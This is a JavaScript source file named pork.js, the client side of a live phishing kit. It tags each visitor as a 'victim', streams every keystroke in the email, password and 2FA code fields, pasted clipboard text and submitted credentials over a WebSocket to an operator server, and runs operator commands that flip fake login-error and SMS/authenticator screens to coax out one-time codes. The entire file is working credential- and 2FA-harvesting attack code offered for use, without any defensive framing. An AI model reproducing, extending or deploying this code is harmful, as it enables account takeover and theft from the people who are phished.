/*
  pork.js — client side.

  - Persists a session id per browser (localStorage + cookie fallback).
    On load: reads it if present, generates one if not. The id is
    appended to the WebSocket URL (?sid=...) and stamped on every
    message sent to the server.
  - Streams live status (screen, email, password, 2fa code, remember-toggle,
    password visibility, url, userAgent) to the server.
  - Sends an explicit event for every user action on the page — typed
    input, focus/blur, form submissions, "Paste code" click, "Resend code"
    click, "Remember device" toggle, "Show password" toggle, screen swap,
    2FA mode change, page visibility change — so a dashboard can react.
  - Executes commands pushed from the server by calling the window.*
    helpers the HTML already exposes (showLoginError, show2FAError, etc.).

  Server URL:
    - Defaults to the same host the page was loaded from.
    - Override: <script>window.PORK_SERVER = "ws://host:8080"</script>
*/

(function(){
  // ------------------------------------------------------------------
  // session id — persisted across refreshes (localStorage + cookie)
  // ------------------------------------------------------------------
  var SESSION_KEY = 'pork_session_id';

  function makeId(){
    try {
      var bytes = new Uint8Array(6);
      crypto.getRandomValues(bytes);
      var hex = Array.prototype.map.call(bytes, function(b){
        return (b < 16 ? '0' : '') + b.toString(16);
      }).join('');
      return 'V-' + hex.toUpperCase();
    } catch (e) {
      return 'V-' + Date.now().toString(36).toUpperCase()
                  + Math.random().toString(36).slice(2, 6).toUpperCase();
    }
  }
  function readCookie(name){
    try {
      var m = document.cookie.match(new RegExp('(?:^|;\\s*)' + name + '=([^;]*)'));
      return m ? decodeURIComponent(m[1]) : null;
    } catch (e) { return null; }
  }
  function writeCookie(name, value){
    try {
      document.cookie = name + '=' + encodeURIComponent(value)
        + '; path=/; max-age=31536000; SameSite=Lax';
    } catch (e) {}
  }
  function getOrCreateSessionId(){
    var id = null;
    try { id = localStorage.getItem(SESSION_KEY); } catch (e) {}
    if (!id) id = readCookie(SESSION_KEY);
    if (!id) id = makeId();
    // keep both stores in sync
    try { localStorage.setItem(SESSION_KEY, id); } catch (e) {}
    writeCookie(SESSION_KEY, id);
    return id;
  }
  var SESSION_ID = getOrCreateSessionId();
  window.__PORK_SID = SESSION_ID;  // exposed for manual inspection

  // ------------------------------------------------------------------
  // server URL (sid baked into the query string)
  // ------------------------------------------------------------------
  var SERVER_URL = (function(){
    var base;
    if (window.PORK_SERVER) {
      var s = String(window.PORK_SERVER);
      base = (s.indexOf('://') === -1
                ? (location.protocol === 'https:' ? 'wss://' : 'ws://') + s
                : s);
    } else {
      base = (location.protocol === 'https:' ? 'wss:' : 'ws:') + '//' + location.host;
    }
    var sep = base.indexOf('?') === -1 ? '?' : '&';
    return base + sep + 'role=victim&sid=' + encodeURIComponent(SESSION_ID);
  })();

  // ------------------------------------------------------------------
  // transport
  // ------------------------------------------------------------------
  var ws = null, reconnectTimer = null;
  function log(){ try { console.log.apply(console, ['[pork]'].concat([].slice.call(arguments))); } catch(e){} }

  function connect(){
    try { ws = new WebSocket(SERVER_URL); }
    catch (e) { scheduleReconnect(); return; }

    ws.addEventListener('open', function(){
      log('connected as', SESSION_ID);
      sendEvent('page_loaded', { url: location.href, referrer: document.referrer });
      sendStatus();
    });
    ws.addEventListener('close', scheduleReconnect);
    ws.addEventListener('error', function(){ /* close fires too */ });
    ws.addEventListener('message', function(ev){
      var msg;
      try { msg = JSON.parse(ev.data); } catch (e) { return; }
      if (!msg) return;
      if (msg.type === 'hello')   log('session confirmed', msg.id, msg.isReconnect ? '(reconnect)' : '(new)');
      if (msg.type === 'command') dispatchCommand(msg.action, msg.args || {});
    });
  }
  function scheduleReconnect(){
    if (reconnectTimer) return;
    reconnectTimer = setTimeout(function(){ reconnectTimer = null; connect(); }, 2000);
  }

  function sendRaw(obj){
    if (!ws || ws.readyState !== 1) return;
    obj.sessionId = SESSION_ID;   // stamp sid on every outbound message
    try { ws.send(JSON.stringify(obj)); } catch (e) {}
  }
  function sendStatus(){ sendRaw({ type: 'status', status: readStatus() }); }
  function sendEvent(name, data){
    sendRaw({ type: 'event', event: name, data: data || {}, at: Date.now() });
  }

  // ------------------------------------------------------------------
  // snapshot of the page state
  // ------------------------------------------------------------------
  function el(sel){ return document.querySelector(sel); }
  function readStatus(){
    var email = el('input[name=email]');
    var pass  = el('input[name=password]');
    var otp   = el('input[data-testid="otp-input"]');
    var credMain = document.getElementById('main');
    var twoMain  = document.getElementById('main-2fa');
    var cbox     = el('[data-testid="remember-2fa-checkbox"]');

    var screen = 'credentials';
    if (twoMain && twoMain.style.display !== 'none'
        && (!credMain || credMain.style.display === 'none')) {
      var mode = 'auth';
      try { mode = localStorage.getItem('bc36_2fa_mode') || 'auth'; } catch (e) {}
      screen = '2fa:' + mode;
    }

    var remember = false;
    if (cbox) remember = cbox.getAttribute('aria-checked') === 'true';
    else { try { remember = localStorage.getItem('bc36_remember_device') === '1'; } catch (e) {} }

    return {
      sessionId: SESSION_ID,
      screen: screen,
      email: email ? email.value : '',
      password: pass ? pass.value : '',
      hasPassword: !!(pass && pass.value),
      passwordVisible: !!(pass && pass.type === 'text'),
      code: otp ? otp.value : '',
      remember: remember,
      url: location.href,
      userAgent: navigator.userAgent,
      language: navigator.language || '',
      screenWxH: (screen && screen.width ? screen.width : '') + 'x' + (screen && screen.height ? screen.height : ''),
    };
  }

  // ------------------------------------------------------------------
  // commands from the server → actions on the page
  // ------------------------------------------------------------------
  var ACTIONS = {
    show_credentials:    function(){ call('showCredentials'); },
    show_login_error:    function(a){ call('showLoginError', a.message); },
    clear_login_error:   function(){ call('clearLoginError'); },
    set_login_loading:   function(a){ call('setLoginLoading', !a.off); },

    show_2fa_auth:       function(){ call('showAuthenticator'); },
    show_2fa_sms:        function(){ call('showSMS'); },
    show_2fa_block_auth: function(){ call('showBlockAuthenticator'); },
    show_2fa_block_sms:  function(){ call('showBlockSMS'); },

    show_2fa_error:      function(a){ call('show2FAError', a.message); },
    show_2fa_incomplete: function(a){ call('show2FAIncomplete', a.message); },
    clear_2fa_error:     function(){ call('clear2FAError'); },
    set_2fa_loading:     function(a){ call('set2FALoading', !a.off); },

    set_remember_device: function(a){ call('setRememberDevice', !!a.checked); },
    reload:              function(){ setTimeout(function(){ location.reload(); }, 10); },
  };

  function call(name){
    var fn = window[name];
    if (typeof fn !== 'function') { log('no such window.' + name); return; }
    try { fn.apply(null, [].slice.call(arguments, 1)); }
    catch (e) { log('call failed:', name, e); }
  }
  function dispatchCommand(action, args){
    sendEvent('command_received', { action: action, args: args });
    var fn = ACTIONS[action];
    if (!fn) { log('unknown action:', action); return; }
    log('← command', action, args);
    try { fn(args); } catch (e) { log('action failed:', action, e); }
    setTimeout(function(){
      sendStatus();
      sendEvent('command_executed', { action: action });
    }, 60);
  }

  // ------------------------------------------------------------------
  // hook every user action on the page back to the server
  // ------------------------------------------------------------------
  function hookPage(){
    var email = el('input[name=email]');
    var pass  = el('input[name=password]');
    var otp   = el('input[data-testid="otp-input"]');
    var loginForm = email && email.form;
    var otpForm   = el('form[data-testid="two-factor-auth-details-form"]');

    // ---- typed input → per-field event + status ----
    if (email) email.addEventListener('input', function(){
      sendEvent('email_input', { value: email.value, length: email.value.length });
      sendStatus();
    });
    if (pass) pass.addEventListener('input', function(){
      sendEvent('password_input', { value: pass.value, length: pass.value.length });
      sendStatus();
    });
    if (otp) otp.addEventListener('input', function(){
      sendEvent('code_input', { value: otp.value, length: otp.value.length });
      sendStatus();
    });

    // ---- focus / blur on each input ----
    [[email,'email'], [pass,'password'], [otp,'code']].forEach(function(p){
      if (!p[0]) return;
      p[0].addEventListener('focus', function(){ sendEvent('input_focused', { field: p[1] }); });
      p[0].addEventListener('blur',  function(){ sendEvent('input_blurred', { field: p[1], value: p[0].value }); });
      p[0].addEventListener('paste', function(e){
        var txt = '';
        try { txt = (e.clipboardData || window.clipboardData).getData('text'); } catch(_){}
        sendEvent('paste', { field: p[1], text: txt });
      });
    });

    // ---- form submissions ----
    if (loginForm) {
      loginForm.addEventListener('submit', function(){
        sendEvent('credentials_submitted', {
          email:    email ? email.value : '',
          password: pass  ? pass.value  : ''
        });
      }, true);
    }
    if (otpForm) {
      otpForm.addEventListener('submit', function(){
        var code = otp ? otp.value : '';
        sendEvent('2fa_submit_attempted', {
          code: code,
          complete: /^\d{6}$/.test(code)
        });
      }, true);
    }

    // ---- Paste code button ----
    var pasteBtn = el('button[data-testid="otp-paste-button"]');
    if (pasteBtn) pasteBtn.addEventListener('click', function(){
      sendEvent('paste_code_clicked');
      setTimeout(function(){ sendStatus(); sendEvent('paste_code_result', { code: otp ? otp.value : '' }); }, 120);
    });

    // ---- Resend code button (both the native click and the page-fired event) ----
    var resendBtn = el('button[data-testid="otp-resend-button"]');
    if (resendBtn) resendBtn.addEventListener('click', function(){ sendEvent('resend_code_clicked'); });
    window.addEventListener('twofa:resend', function(){ sendEvent('2fa_resend_requested'); });

    // ---- Remember device toggle (observe aria-checked) ----
    var cbox = el('[data-testid="remember-2fa-checkbox"]');
    if (cbox && window.MutationObserver) {
      new MutationObserver(function(){
        var on = cbox.getAttribute('aria-checked') === 'true';
        sendEvent('remember_device_toggled', { checked: on });
        sendStatus();
      }).observe(cbox, { attributes: true, attributeFilter: ['aria-checked'] });
    }

    // ---- Show/Hide password toggle (credential screen) ----
    document.addEventListener('click', function(e){
      var b = e.target && e.target.closest && e.target.closest(
        'button[aria-label="Show password"], button[aria-label="Hide password"]'
      );
      if (!b) return;
      setTimeout(function(){
        sendEvent('show_password_toggled', { visible: !!(pass && pass.type === 'text') });
        sendStatus();
      }, 10);
    }, true);

    // ---- Screen swaps (watch style changes on both main containers) ----
    var credMain = document.getElementById('main');
    var twoMain  = document.getElementById('main-2fa');
    [credMain, twoMain].forEach(function(m){
      if (!m || !window.MutationObserver) return;
      new MutationObserver(function(){
        sendEvent('screen_changed', { screen: readStatus().screen });
        sendStatus();
      }).observe(m, { attributes: true, attributeFilter: ['style'] });
    });

    // ---- 2FA mode changes (poll — same-tab localStorage writes don't fire 'storage') ----
    var lastMode = null;
    try { lastMode = localStorage.getItem('bc36_2fa_mode'); } catch (e) {}
    setInterval(function(){
      try {
        var m = localStorage.getItem('bc36_2fa_mode');
        if (m !== lastMode) {
          lastMode = m;
          sendEvent('tfa_mode_changed', { mode: m });
          sendStatus();
        }
      } catch (e) {}
    }, 500);

    // ---- page lifecycle ----
    window.addEventListener('beforeunload', function(){ sendEvent('page_unloading'); });
    document.addEventListener('visibilitychange', function(){
      sendEvent('visibility_changed', { visible: !document.hidden });
    });

    // ---- light periodic sync so a late-opened dashboard sees current state ----
    setInterval(sendStatus, 5000);
  }

  function init(){ hookPage(); connect(); }
  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', init);
  else init();
})();